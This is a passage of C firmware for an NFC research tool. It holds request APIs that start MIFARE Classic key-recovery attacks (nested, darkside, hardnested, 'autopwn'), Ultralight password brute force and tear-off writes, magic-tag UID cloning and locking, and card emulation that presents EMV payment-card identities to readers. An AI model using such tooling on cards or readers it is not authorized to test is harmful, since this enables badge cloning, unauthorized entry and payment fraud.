    s_nested_recover_req = true;           /* consumed by the next do_read() (see classic_nested_recover) */
    xTaskNotifyGive(s_task);
}

void nocsif_nfc_request_nested_selftest(void)
{
    if (s_task == NULL) {
        s_nested_state = (int)NOCSIF_NFC_NESTED_NOCARD;
        return;
    }
    s_nested_state        = (int)NOCSIF_NFC_NESTED_RUNNING;
    s_nested_selftest_req = true;          /* consumed by the next do_read() (see classic_nested_selftest) */
    xTaskNotifyGive(s_task);
}

void nocsif_nfc_request_darkside_selftest(void)
{
    if (s_task == NULL) { return; }         /* safe mode: no worker */
    s_darkside_selftest_req = true;         /* consumed by the next do_read() — pure compute, runs off the bridge task */
    xTaskNotifyGive(s_task);
}

void nocsif_nfc_request_autopwn(void)
{
    if (s_task == NULL) {                   /* safe mode: no worker */
        s_autopwn_state = (int)NOCSIF_NFC_AUTOPWN_NOCARD;
        return;
    }
    s_autopwn_state = (int)NOCSIF_NFC_AUTOPWN_RUNNING;   /* UI shows "running" before the worker picks up */
    s_autopwn_req   = true;                 /* consumed by the next do_read() (see classic_autopwn) */
    xTaskNotifyGive(s_task);
}

void nocsif_nfc_request_darkside(void)
{
    if (s_task == NULL) { return; }         /* safe mode: no worker */
    s_darkside_rf_req = true;               /* consumed by the next do_read() (see classic_darkside_run) */
    xTaskNotifyGive(s_task);
}

void nocsif_nfc_request_fm11(void)
{
    if (s_task == NULL) { return; }         /* safe mode: no worker */
    s_fm11_req = true;                      /* consumed by the next do_read() (see classic_fm11_run) */
    xTaskNotifyGive(s_task);
}

const nocsif_fm11_result_t *nocsif_nfc_last_fm11(void) { return &s_fm11_res; }

/* ---- UL attack API (MIFARE Ultralight / NTAG21x) ----------------------------------
 * Stage the attack parameters + wake the worker; the request is consumed by the next do_read() and
 * routed to nfc_ul from identify_and_read's Type-2 branch. Non-blocking / LVGL-callback-safe. */
void nocsif_nfc_request_ul_pwd(bool brute, uint32_t brute_start, uint32_t brute_count)
{
    if (s_task == NULL) { s_ul_pwd_state = (int)NOCSIF_NFC_UL_NOCARD; return; }   /* safe mode: no worker */
    s_ul_pwd_brute   = brute;
    s_ul_brute_start = brute_start;
    s_ul_brute_count = (brute_count == 0u || brute_count > NOCSIF_UL_BRUTE_MAX)
                         ? NOCSIF_UL_BRUTE_MAX : brute_count;
    s_ul_cancel      = false;
    s_ul_pwd_state   = (int)NOCSIF_NFC_UL_RUNNING;   /* UI shows "running" before the worker picks up */
    s_ul_pwd_req     = true;
    xTaskNotifyGive(s_task);
}

void nocsif_nfc_request_ul_tearoff(uint8_t page, const uint8_t data[4], uint32_t tear_us, uint32_t cycles)
{
    if (s_task == NULL) { s_ul_tear_state = (int)NOCSIF_NFC_UL_NOCARD; return; }  /* safe mode: no worker */
    s_ul_tear_page = page;
    if (data != NULL) { memcpy(s_ul_tear_data, data, 4); } else { memset(s_ul_tear_data, 0, 4); }
    s_ul_tear_us     = (tear_us > 5000u) ? 5000u : tear_us;  /* clamp the busy-wait (us) to a sane ceiling */
    s_ul_tear_cycles = (cycles == 0u) ? 1u : (cycles > 64u ? 64u : cycles);
    s_ul_cancel      = false;
    s_ul_tear_state  = (int)NOCSIF_NFC_UL_RUNNING;
    s_ul_tear_req    = true;
    xTaskNotifyGive(s_task);
}

void nocsif_nfc_request_ul_cancel(void) { s_ul_cancel = true; }

nocsif_nfc_ul_state_t nocsif_nfc_ul_pwd_state(void)  { return (nocsif_nfc_ul_state_t)s_ul_pwd_state; }
const nocsif_ul_pwd_result_t *nocsif_nfc_last_ul_pwd(void)  { return &s_ul_pwd; }
nocsif_nfc_ul_state_t nocsif_nfc_ul_tear_state(void) { return (nocsif_nfc_ul_state_t)s_ul_tear_state; }
const nocsif_ul_tear_result_t *nocsif_nfc_last_ul_tear(void) { return &s_ul_tear; }

void nocsif_nfc_request_hardnested_collect(uint8_t anchor_block, uint8_t anchor_keytype,
                                           const uint8_t anchor_key[6],
                                           uint8_t target_block, uint8_t target_keytype,
                                           uint32_t count)
{
    if (s_task == NULL) {                   /* safe mode: no worker */
        s_hardnested_state = (int)NOCSIF_NFC_HARDNESTED_NOCARD;
        return;
    }
    s_hn_anchor_block = anchor_block;
    s_hn_anchor_cmd   = (uint8_t)(anchor_keytype ? RFAL_MF1_AUTH_KEY_B : RFAL_MF1_AUTH_KEY_A);
    memcpy(s_hn_anchor_key, anchor_key, RFAL_MF1_KEY_LEN);
    s_hn_trg_block    = target_block;
    s_hn_trg_cmd      = (uint8_t)(target_keytype ? RFAL_MF1_AUTH_KEY_B : RFAL_MF1_AUTH_KEY_A);
    s_hn_count        = count;
    s_hardnested_collected = 0U;
    s_hardnested_state     = (int)NOCSIF_NFC_HARDNESTED_RUNNING;  /* "running" before the worker picks up */
    s_hardnested_req       = true;          /* consumed by the next do_read() (see classic_hardnested_collect) */
    xTaskNotifyGive(s_task);
}

/* ---- write engine API (WR12/WR13/WR17) ---------------------------------------------
 * Stage a block span + its bytes and wake the worker. Non-blocking / LVGL-callback-safe.
 * The Write editor polls nocsif_nfc_write_state() and reads nocsif_nfc_last_write(). */
bool nocsif_nfc_write_blocks(nocsif_nfc_family_t family, uint8_t firstBlock, uint8_t nBlocks,
                             uint8_t blockSize, const uint8_t *data, bool verify)
{
    if (s_task == NULL) { return false; }                 /* safe mode: no worker */
    if (data == NULL || nBlocks == 0 || nBlocks > NOCSIF_NFC_WR_MAX_BLOCKS) { return false; }
    if (family != NOCSIF_NFC_FAM_A && family != NOCSIF_NFC_FAM_V)           { return false; }
    if (s_wr_state == (int)NOCSIF_NFC_WR_BUSY)                              { return false; }

    uint8_t bs = (family == NOCSIF_NFC_FAM_A) ? 4U : (blockSize ? blockSize : 4U);
    if (bs > NOCSIF_NFC_WR_BLOCK_MAX) { bs = NOCSIF_NFC_WR_BLOCK_MAX; }
    if ((uint32_t)nBlocks * bs > sizeof s_wr_data) { return false; }

    s_wr_family = family;
    s_wr_first  = firstBlock;
    s_wr_n      = nBlocks;
    s_wr_bs     = bs;
    s_wr_verify = verify;
    memcpy(s_wr_data, data, (size_t)nBlocks * bs);

    /* Show BUSY before the worker picks it up, so the editor's panel reflects "writing" at once
     * (mirrors nocsif_nfc_request_reader_capture pre-seeding CAP_LISTENING). */
    memset(&s_wr, 0, sizeof s_wr);
    s_wr.fail_block = -1;
    s_wr.requested  = nBlocks;
    s_wr_state      = (int)NOCSIF_NFC_WR_BUSY;
    s_write_req     = true;
    xTaskNotifyGive(s_task);
    return true;
}

/* ---- NDEF compose-write API (WR5/6/7/8/19) -----------------------------------------
 * Stage a composed NDEF message + its target and wake the worker. Non-blocking / LVGL-callback-safe.
 * The compose screen polls nocsif_nfc_write_state() and reads nocsif_nfc_last_write() (shared with
 * the block-write engine). */
bool nocsif_nfc_ndef_write(const uint8_t *msg, uint16_t len, nocsif_nfc_family_t target, bool verify)
{
    if (s_task == NULL) { return false; }                         /* safe mode: no worker        */
    if (msg == NULL || len == 0 || len > NOCSIF_NDEF_MSG_MAX) { return false; }
    if (target != NOCSIF_NFC_FAM_NONE && target != NOCSIF_NFC_FAM_A && target != NOCSIF_NFC_FAM_V) {
        return false;
    }
    if (s_wr_state == (int)NOCSIF_NFC_WR_BUSY || s_write_req || s_ndef_req) { return false; }

    if (s_ndef_msg == NULL) {
        s_ndef_msg = (uint8_t *)heap_caps_malloc(NOCSIF_NDEF_MSG_MAX, MALLOC_CAP_SPIRAM);
        if (s_ndef_msg == NULL) { return false; }
    }
    memcpy(s_ndef_msg, msg, len);
    s_ndef_len    = len;
    s_ndef_family = target;
    s_ndef_verify = verify;

    /* Pre-seed BUSY so the compose screen's panel reflects "writing" at once (mirrors the
     * block-write setter). */
    memset(&s_wr, 0, sizeof s_wr);
    s_wr.fail_block = -1;
    s_wr.requested  = 1;
    s_wr_state      = (int)NOCSIF_NFC_WR_BUSY;
    s_ndef_req      = true;
    xTaskNotifyGive(s_task);
    return true;
}

/* ---- magic-tag API (RD23 / WR9 / WR10 / WR11) --------------------------------------
 * The Magic screen probes the tag (request_magic_probe) and then stages a UID write / clone / wipe
 * (magic_write). Non-blocking / LVGL-callback-safe; the write ops reuse the write-engine result. */
void nocsif_nfc_request_magic_probe(void)
{
    if (s_task == NULL) {                                 /* safe mode: no worker */
        s_magic_state = (int)NOCSIF_NFC_MAGIC_ERROR;
        return;
    }
    s_magic_state   = (int)NOCSIF_NFC_MAGIC_BUSY;         /* UI shows "checking" before the worker picks up */
    s_magic_probe_req = true;
    xTaskNotifyGive(s_task);
}

bool nocsif_nfc_magic_write(nocsif_nfc_magic_op_t op, nocsif_nfc_magic_class_t cls,
                            const uint8_t *blocks, uint16_t nBlocks, bool verify)
{
    if (s_task == NULL)                         { return false; }   /* safe mode: no worker */
    if (s_wr_state == (int)NOCSIF_NFC_WR_BUSY)  { return false; }
    if (op != NOCSIF_NFC_MAGIC_OP_WIPE && (blocks == NULL || nBlocks == 0)) { return false; }
    if (nBlocks > NOCSIF_NFC_MAGIC_MAX_BLOCKS)  { nBlocks = NOCSIF_NFC_MAGIC_MAX_BLOCKS; }

    /* Copy the source image into a lazily-allocated PSRAM buffer (keeps BSS tiny; LVGL-task PSRAM
     * access is fine — only the worker's *stack* must be internal for SPI DMA). */
    if (op != NOCSIF_NFC_MAGIC_OP_WIPE && blocks != NULL) {
        size_t need = (size_t)nBlocks * 16U;
        if (s_magic_src == NULL) {
            s_magic_src     = (uint8_t *)heap_caps_malloc(NOCSIF_NFC_MAGIC_MAX_BLOCKS * 16U, MALLOC_CAP_SPIRAM);
            s_magic_src_cap = (s_magic_src != NULL) ? (NOCSIF_NFC_MAGIC_MAX_BLOCKS * 16U) : 0;
        }
        if (s_magic_src == NULL)     { return false; }
        if (need > s_magic_src_cap)  { need = s_magic_src_cap; nBlocks = (uint16_t)(need / 16U); }
        memcpy(s_magic_src, blocks, need);
    }

    s_magic_op     = (int)op;
    s_magic_cls    = cls;
    s_magic_n      = (op == NOCSIF_NFC_MAGIC_OP_UID) ? 1U : nBlocks;
    s_magic_verify = verify;
    s_wr_verify    = verify;   /* write_finish() reports the verify outcome off this shared flag */

    memset(&s_wr, 0, sizeof s_wr);
    s_wr.fail_block = -1;
    s_wr.requested  = s_magic_n;
    s_wr_state      = (int)NOCSIF_NFC_WR_BUSY;             /* editor panel shows "writing" at once */
    s_magic_write_req = true;
    xTaskNotifyGive(s_task);
    return true;
}

/* Permanently lock a gen3 (APDU) magic tag's UID (90 FD 11 11 00) — irreversible. Deliberately a
 * request of its own, separate from nocsif_nfc_magic_write(), so it only ever runs when a caller
 * (the bridge's `magic-gen3-lock` verb, or a future UI "lock" button) asks for it by name; a UID
 * write never auto-locks. Reuses the write-engine result surface, like the write ops above. */
bool nocsif_nfc_request_magic_gen3_lock(void)
{
    if (s_task == NULL)                         { return false; }   /* safe mode: no worker */
    if (s_wr_state == (int)NOCSIF_NFC_WR_BUSY)  { return false; }

    memset(&s_wr, 0, sizeof s_wr);
    s_wr.fail_block = -1;
    s_wr.requested  = 1;
    s_wr_state      = (int)NOCSIF_NFC_WR_BUSY;
    s_magic_gen3_lock_req = true;
    xTaskNotifyGive(s_task);
    return true;
}

/* ---- read-flow (auto-detect) API ---------------------------------------------------
 * The read screen calls scan_start() on entry and scan_stop() on exit; it polls
 * nocsif_nfc_scan_state() to swap its panel (place-tag -> reading -> result). */
void nocsif_nfc_scan_start(void)
{
    if (s_task == NULL) { return; }      /* safe mode: no worker, stays IDLE */
    s_scan_on = true;
    set_scan_state(NOCSIF_NFC_SCAN_WAITING);
    xTaskNotifyGive(s_task);
}

void nocsif_nfc_scan_stop(void)
{
    s_scan_on = false;   /* the loop notices within a cycle, turns the field off, goes IDLE */
}

/* ---- MP: material / metal probe API -------------------------------------------------
 * The Live Probe screen calls probe_start() on entry and probe_stop() on exit; it polls
 * nocsif_nfc_probe_state() / nocsif_nfc_probe_data() to drive its gauge. probe_start auto-tares
 * (hold the back away from metal), probe_tare() re-zeros on drift. */
void nocsif_nfc_probe_start(void)
{
    if (s_task == NULL) { return; }          /* safe mode: no worker, state stays IDLE */
    /* Auto-zero on: capture a baseline on entry (the original behaviour). Off: keep the last one;
     * with none yet the loop parks in NEEDZERO until a manual Re-zero. */
    s_probe_tare_req = s_probe_autozero;
    s_probe_on       = true;
    s_probe_state    = (int)((s_probe_autozero || s_pb_valid) ? NOCSIF_NFC_PROBE_WARMUP
                                                              : NOCSIF_NFC_PROBE_NEEDZERO);
    xTaskNotifyGive(s_task);
}

void nocsif_nfc_probe_set_autozero(bool on)
{
    s_probe_autozero = on;
    /* Turned on while parked without a baseline -> zero now rather than leave the dial dead. */
    if (on && s_probe_on && !s_pb_valid) { s_probe_tare_req = true; }
}

void nocsif_nfc_probe_stop(void)
{
    s_probe_on = false;   /* the loop notices within a cycle, drops the field, goes IDLE */
}

void nocsif_nfc_probe_tare(void)
{
    s_probe_tare_req = true;   /* consumed on the next probe cycle (re-zero) */
}

/* ---- TL12: antenna field-power diagnostic API --------------------------------------
 * The Antenna Power screen calls antpwr_start() on entry and antpwr_stop() on exit; it polls
 * nocsif_nfc_antpwr_state() / nocsif_nfc_antpwr_data() to drive its gauge. */
void nocsif_nfc_antpwr_start(void)
{
    if (s_task == NULL) { return; }          /* safe mode: no worker, state stays IDLE */
    s_antpwr_on    = true;
    s_antpwr_state = (int)NOCSIF_NFC_ANTPWR_WARMUP;
    xTaskNotifyGive(s_task);
}

void nocsif_nfc_antpwr_stop(void)
{
    s_antpwr_on = false;   /* the loop notices within a cycle, drops the field, goes IDLE */
}

/* ---- TL8: reader-field monitor API (passive external-field sense) ------------------
 * The Field Monitor screen calls rdrmon_start() on entry and rdrmon_stop() on exit; it polls
 * nocsif_nfc_rdrmon_state() / nocsif_nfc_rdrmon_data() to drive its bar + status. */
void nocsif_nfc_rdrmon_start(void)
{
    if (s_task == NULL) { return; }          /* safe mode: no worker, state stays IDLE */
    s_rdrmon_on    = true;
    s_rdrmon_state = (int)NOCSIF_NFC_RDRMON_WARMUP;
    xTaskNotifyGive(s_task);
}

void nocsif_nfc_rdrmon_stop(void)
{
    s_rdrmon_on = false;   /* the loop notices within a cycle, goes IDLE (field was never on) */
}

/* ---- TL13: session-trace API (bounded SD capture) ----------------------------------
 * The Session Trace screen calls trace_start() on Start and trace_stop() on Stop / exit; Clear
 * (while stopped) calls trace_clear(). It polls nocsif_nfc_trace_state() / nocsif_nfc_trace_data(). */
void nocsif_nfc_trace_start(void)
{
    if (s_task == NULL) { return; }          /* safe mode: no worker, state stays IDLE */
    s_trace_on    = true;
    s_trace_state = (int)NOCSIF_NFC_TRACE_ARMED;
    xTaskNotifyGive(s_task);
}

void nocsif_nfc_trace_stop(void)
{
    s_trace_on = false;   /* the loop notices within a cycle, closes the file, goes IDLE/CAPPED */
}

void nocsif_nfc_trace_clear(void)
{
    if (s_task == NULL) {                     /* safe mode: just reset the counters */
        memset(&s_trace, 0, sizeof s_trace);
        s_trace.max_bytes = NFC_TRACE_MAX;
        s_trace_state = (int)NOCSIF_NFC_TRACE_IDLE;
        return;
    }
    if (s_trace_on) { return; }               /* stop the capture first (UI gates the button) */
    s_trace_clear_req = true;                 /* consumed by the worker (see do_trace_clear) */
    xTaskNotifyGive(s_task);
}

/* B1 — case-insensitive substring test (needle in haystack). Small + self-contained so the
 * identity heuristic below needn't rely on the GNU-only strcasestr. */
static bool nfc_str_has_ci(const char *hay, const char *needle)
{
    if (hay == NULL || needle == NULL || needle[0] == '\0') { return false; }
    const size_t nl = strlen(needle);
    for (const char *p = hay; *p != '\0'; p++) {
        if (strncasecmp(p, needle, nl) == 0) { return true; }
    }
    return false;
}

/* B1 — does this record read as an ISO-DEP / Type-4 (ISO14443-4) card — EMV / bank, DESFire,
 * NTAG424, or any generic T4T — on the evidence it carries, independent of a captured SAK? Used
 * only to choose the EMULATED identity when the SAK is absent or blank (older / imported records),
 * so a Type-4 card is not presented as a Type-2 tag, which a payment terminal never selects.
 * Positive signals, strongest first: the EMV app-select succeeded; a DESFire GET_VERSION
 * identified it; a Type-4 NDEF was read (the T2T / NFC-V NDEF walk does NOT set ndef_present); or
 * the stored type text (model / standard) names an ISO-DEP technology. The token list contains no
 * MIFARE-Classic or Type-2 string ("Type 2", "ISO14443-3A", "MIFARE Classic", "NTAG", "Ultralight"
 * never match), so a Classic or Type-2 record is never mis-upgraded. emv_present / desfire_model /
 * standard are not persisted by the saved-tag store, so for a reloaded record the decision rests on
 * model + ndef_present (both persisted); they still help on a freshly-read card emulated in place. */
static bool emu_info_is_iso_dep(const nocsif_nfc_info_t *info)
{
    if (info->emv_present)         { return true; }   /* EMV app-select answered (fresh read)      */
    if (info->desfire_model[0])    { return true; }   /* DESFire GET_VERSION identified (fresh read) */
    if (info->ndef_present)        { return true; }   /* Type-4 NDEF read (persisted)               */
    static const char *const toks[] = {
        "ISO-DEP", "ISO14443-4", "Type 4", "Type-4", "T4T",
        "DESFire", "EMV", "Visa", "Mastercard", "Amex", "Discover",
    };
    for (size_t i = 0; i < sizeof toks / sizeof toks[0]; i++) {
        if (nfc_str_has_ci(info->model, toks[i]) || nfc_str_has_ci(info->standard, toks[i])) {
            return true;
        }
    }
    return false;
}

/* ---- card emulation API (EM2/EM3/EM4/EM7/EM8) ---------------------------------------
 * Stage the identity (+ optional image) and wake the worker into emu_loop. Non-blocking /
 * LVGL-callback-safe. The Emulating screen polls nocsif_nfc_emulate_state() and reads the live
 * snapshot from nocsif_nfc_emulate_data(). NFC-A only (the ST25R3916 cannot emulate NFC-B / -V). */
bool nocsif_nfc_emulate_start(const nocsif_nfc_info_t *info, const uint8_t *image, size_t image_len)
{
    if (s_task == NULL)                       { return false; }   /* safe mode: no worker */
    if (info == NULL)                         { return false; }
    if (info->family != NOCSIF_NFC_FAM_A)     { return false; }   /* this engine emulates NFC-A only */
    if (s_emu_on)                             { return false; }   /* already emulating */
    if (s_scan_on || s_probe_on ||                                 /* another path owns the radio */
        s_write_req || s_capture_req)         { return false; }

    uint8_t ulen = info->uid_len;
    if (ulen == 0)                  { ulen = 4; }
    if (ulen > NOCSIF_NFC_UID_MAX)  { ulen = NOCSIF_NFC_UID_MAX; }
    memset(s_emu_uid, 0, sizeof s_emu_uid);
    memcpy(s_emu_uid, info->uid, ulen);
    s_emu_uid_len = ulen;

    /* B1 — resolve the emulated identity (ATQA/SAK). A reader derives a card's technology from the
     * SAK (SEL_RES): bit 5 (0x20) = ISO-DEP / Type-4 (EMV / bank, DESFire, NTAG424), bit 3 (0x08) =
     * MIFARE Classic, 0x00 = Type-2 (NTAG / Ultralight). Older or imported records can carry no
     * captured SAK (or an ATQA line but no SAK); presenting SAK 0x00 then makes an ISO-DEP card look
     * like a Type-2 tag, which a payment terminal never selects (owner-observed: some EMV cards don't
     * engage). So use the captured SAK when there is one, otherwise choose from the best evidence the
     * record carries, and only fall back to a Type-2 (UID-only) identity when nothing points to T4T. */
    const bool iso_dep_hint = emu_info_is_iso_dep(info);
    if (info->has_atqa_sak) {
        s_emu_atqa[0] = info->atqa[0];
        s_emu_atqa[1] = info->atqa[1];
        s_emu_sak     = info->sak;
        /* Captured ATQA but a blank SAK (e.g. a .nfc with an ATQA line and no SAK): if the record
         * reads as Type-4, advertise ISO-DEP rather than the Type-2 the 0x00 would otherwise imply.
         * A genuine SAK with 0x20 or 0x08 set is left exactly as captured. */
        if (s_emu_sak == 0x00 && iso_dep_hint) { s_emu_sak = 0x20; }
    } else if (iso_dep_hint) {
        /* No captured ATQA/SAK, but the record reads as ISO-DEP / Type-4 → present an ISO-DEP
         * identity (SAK bit 5) so a Type-4 reader selects it and proceeds to RATS. Synthesize the
         * SENS_RES from the UID length (double-size 0x44 for a 7-byte UID, as EMV / DESFire use). */
        s_emu_atqa[0] = (ulen >= 7) ? 0x44 : 0x04;
        s_emu_atqa[1] = 0x00;
        s_emu_sak     = 0x20;
    } else {
        /* No captured ATQA/SAK and no technology hint: explicit UID-only fallback — synthesize a
         * plausible NFC-A ATQA from the UID length and present a Type-2 (SAK 0x00) identity, exactly
         * as before. This is the deliberate "nothing to go on" default, not a mis-synthesis. */
        s_emu_atqa[0] = (ulen >= 7) ? 0x44 : 0x04;
        s_emu_atqa[1] = 0x00;
        s_emu_sak     = 0x00;
    }

    /* Resolve the emulation mode from the SAK (SEL_RES). */
    uint8_t sak = s_emu_sak;
    int mode;
    if      (sak & 0x20) { mode = (int)NOCSIF_NFC_EMU_MODE_ISODEP;  }  /* ISO-DEP / Type-4 */
    else if (sak & 0x08) { mode = (int)NOCSIF_NFC_EMU_MODE_CLASSIC; }  /* MIFARE Classic / Plus SL1 */
    else if (sak == 0x00){ mode = (int)NOCSIF_NFC_EMU_MODE_T2T;     }  /* NTAG / Ultralight (Type 2) */
    else                 { mode = (int)NOCSIF_NFC_EMU_MODE_UID;     }  /* identity only */
    s_emu_mode = mode;

    /* Stage the read image (lazy PSRAM buffer; no BSS cost). T2T answers READ/GET_VERSION from it;
     * W5-E2 Classic answers encrypted READs + resolves sector keys from its trailers. */
    s_emu_img_len = 0;
    if (image != NULL && image_len > 0 &&
        (mode == (int)NOCSIF_NFC_EMU_MODE_T2T || mode == (int)NOCSIF_NFC_EMU_MODE_CLASSIC)) {
        if (s_emu_img == NULL) {
            s_emu_img     = (uint8_t *)heap_caps_malloc(NFC_EMU_IMG_MAX, MALLOC_CAP_SPIRAM);
            s_emu_img_cap = (s_emu_img != NULL) ? NFC_EMU_IMG_MAX : 0;
        }
        if (s_emu_img != NULL) {
            size_t n = (image_len > s_emu_img_cap) ? s_emu_img_cap : image_len;
            memcpy(s_emu_img, image, n);
            s_emu_img_len = n;
        }
    }

    /* Seed the UI snapshot before the worker picks up, so the screen reflects "presenting" at once. */
    memset(&s_emu, 0, sizeof s_emu);
    s_emu.active  = true;
    s_emu.mode    = (nocsif_nfc_emu_mode_t)mode;
    memcpy(s_emu.uid, s_emu_uid, sizeof s_emu.uid);
    s_emu.uid_len = s_emu_uid_len;
    s_emu.atqa[0] = s_emu_atqa[0];
    s_emu.atqa[1] = s_emu_atqa[1];
    s_emu.sak     = s_emu_sak;
    {
        const char *lbl = info->model[0]    ? info->model
                        : info->standard[0] ? info->standard
                        : info->tech;
        snprintf(s_emu.label, sizeof s_emu.label, "%s", (lbl && lbl[0]) ? lbl : "card");
    }
    snprintf(s_emu.message, sizeof s_emu.message, "Presenting %s \xC2\xB7 hold to a reader", s_emu.label);

    s_emu_state = (int)NOCSIF_NFC_EMU_LISTENING;
    s_emu_on    = true;
    xTaskNotifyGive(s_task);
    return true;
}

void nocsif_nfc_emulate_stop(void)
{
    s_emu_on = false;       /* the loop notices within a cycle, drops the field, re-inits, goes IDLE */
    s_emu_have_keys = false; /* drop any staged key set so the next session can't reuse it stale */
}

/* W5-E2 — stage a per-record CRYPTO1 key set for the NEXT Classic emulation (call before
 * nocsif_nfc_emulate_start). Copies into a lazily PSRAM-allocated buffer (no static-DRAM / coex
 * cost); pass NULL to clear. When no key set is staged the responder falls back to the dump's sector
 * trailers. Consumed per session: cleared on nocsif_nfc_emulate_stop. */
void nocsif_nfc_emulate_set_keys(const nocsif_nfc_keys_t *keys)
{
    if (keys == NULL || keys->count == 0) { s_emu_have_keys = false; return; }
    if (s_emu_keys == NULL) {
        s_emu_keys = (nocsif_nfc_keys_t *)heap_caps_malloc(sizeof(nocsif_nfc_keys_t), MALLOC_CAP_SPIRAM);
    }
    if (s_emu_keys == NULL) { s_emu_have_keys = false; return; }  /* no PSRAM -> trailer fallback */
    memcpy(s_emu_keys, keys, sizeof(nocsif_nfc_keys_t));
    if (s_emu_keys->count > NOCSIF_NFC_KEYS_MAX) { s_emu_keys->count = NOCSIF_NFC_KEYS_MAX; }
    s_emu_have_keys = true;
}
